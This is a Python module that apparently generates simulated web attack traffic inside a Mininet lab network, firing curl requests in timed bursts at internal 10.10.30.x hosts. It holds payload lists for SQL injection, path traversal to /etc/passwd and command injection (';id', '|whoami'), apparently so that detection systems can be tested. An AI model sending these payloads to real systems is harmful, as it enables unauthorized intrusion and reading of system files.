#!/usr/bin/env python3

import random
import time


PROFILES = {
    "sqli": {
        "name": "SQL Injection",
        "target": "10.10.30.20",
        "port": 8080,
        "requests_per_burst": (3, 6),
        "pause": (1.0, 2.5),
    },
    "traversal": {
        "name": "Path Traversal",
        "target": "10.10.30.10",
        "port": 80,
        "requests_per_burst": (3, 6),
        "pause": (1.0, 2.5),
    },
    "command_injection": {
        "name": "Command Injection",
        "target": "10.10.30.20",
        "port": 8080,
        "requests_per_burst": (3, 6),
        "pause": (1.0, 2.5),
    },
    "web_burst": {
        "name": "Repeated Malicious Web Requests",
        "target": "10.10.30.10",
        "port": 80,
        "requests_per_burst": (8, 15),
        "pause": (0.3, 1.0),
    },
}


SQLI_PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1--",
    "\" OR \"1\"=\"1",
    "' UNION SELECT NULL--",
    "' AND 1=1--",
    "' AND 1=2--",
]


TRAVERSAL_PAYLOADS = [
    "../../etc/passwd",
    "../../../etc/passwd",
    "..%2f..%2fetc%2fpasswd",
    "..%252f..%252fetc%252fpasswd",
    "../../var/log/",
    "../../../var/log/",
]


COMMAND_PAYLOADS = [
    ";id",
    "|id",
    "&&id",
    ";whoami",
    "|whoami",
    "&&whoami",
]


WEB_PATHS = [
    "/",
    "/login",
    "/admin",
    "/api",
    "/search",
    "/status",
]


def background(host, command):
    print(
        f"[WEB_ATTACK] {host.name:<10} -> {command}"
    )
    host.cmd(
        command + " >/dev/null 2>&1 &"
    )


def make_sqli_request(target, port):
    payload = random.choice(
        SQLI_PAYLOADS
    )

    return (
        f"curl -s --max-time 3 "
        f"-G "
        f"--data-urlencode \"id={payload}\" "
        f"http://{target}:{port}/search"
    )


def make_traversal_request(target, port):
    payload = random.choice(
        TRAVERSAL_PAYLOADS
    )

    return (
        f"curl -s --max-time 3 "
        f"http://{target}:{port}/{payload}"
    )


def make_command_injection_request(
    target,
    port
):
    payload = random.choice(
        COMMAND_PAYLOADS
    )

    return (
        f"curl -s --max-time 3 "
        f"-G "
        f"--data-urlencode \"cmd={payload}\" "
        f"http://{target}:{port}/api"
    )


def make_web_burst_request(target, port):
    path = random.choice(
        WEB_PATHS
    )

    return (
        f"curl -s --max-time 3 "
        f"http://{target}:{port}{path}"
    )


def run_profile(
    attacker,
    profile_name,
    duration=60
):
    if profile_name not in PROFILES:
        raise ValueError(
            f"Unknown profile: {profile_name}"
        )

    profile = PROFILES[
        profile_name
    ]

    target = profile["target"]
    port = profile["port"]

    print("\n========================================")
    print("       WEB ATTACK PROFILE")
    print("========================================")
    print(
        f"Profile: {profile['name']}"
    )
    print(
        f"Target:  {target}:{port}"
    )
    print(
        f"Duration: {duration} seconds"
    )
    print("========================================\n")

    start = time.time()

    requests = 0
    bursts = 0

    while time.time() - start < duration:

        bursts += 1

        burst_size = random.randint(
            profile["requests_per_burst"][0],
            profile["requests_per_burst"][1],
        )

        print(
            f"[WEB_ATTACK] Burst {bursts}: "
            f"{burst_size} requests"
        )

        for _ in range(burst_size):

            if time.time() - start >= duration:
                break

            if profile_name == "sqli":
                command = make_sqli_request(
                    target,
                    port,
                )

            elif profile_name == "traversal":
                command = make_traversal_request(
                    target,
                    port,
                )

            elif profile_name == "command_injection":
                command = make_command_injection_request(
                    target,
                    port,
                )

            else:
                command = make_web_burst_request(
                    target,
                    port,
                )

            background(
                attacker,
                command,
            )

            requests += 1

            time.sleep(
                random.uniform(
                    0.05,
                    0.20,
                )
            )

        pause = random.uniform(
            profile["pause"][0],
            profile["pause"][1],
        )

        print(
            f"[WEB_ATTACK] Waiting "
            f"{pause:.2f}s..."
        )

        time.sleep(pause)

    elapsed = int(
        time.time() - start
    )

    print("\n========================================")
    print("     WEB ATTACK GENERATION DONE")
    print("========================================")
    print(
        f"Profile:  {profile['name']}"
    )
    print(
        f"Requests: {requests}"
    )
    print(
        f"Bursts:   {bursts}"
    )
    print(
        f"Elapsed:  {elapsed}s"
    )
    print("========================================\n")

    return {
        "requests": requests,
        "bursts": bursts,
        "elapsed": elapsed,
    }


if __name__ == "__main__":
    print(
        "This module is designed to be imported "
        "by the ZASO Mininet enterprise topology."
    )

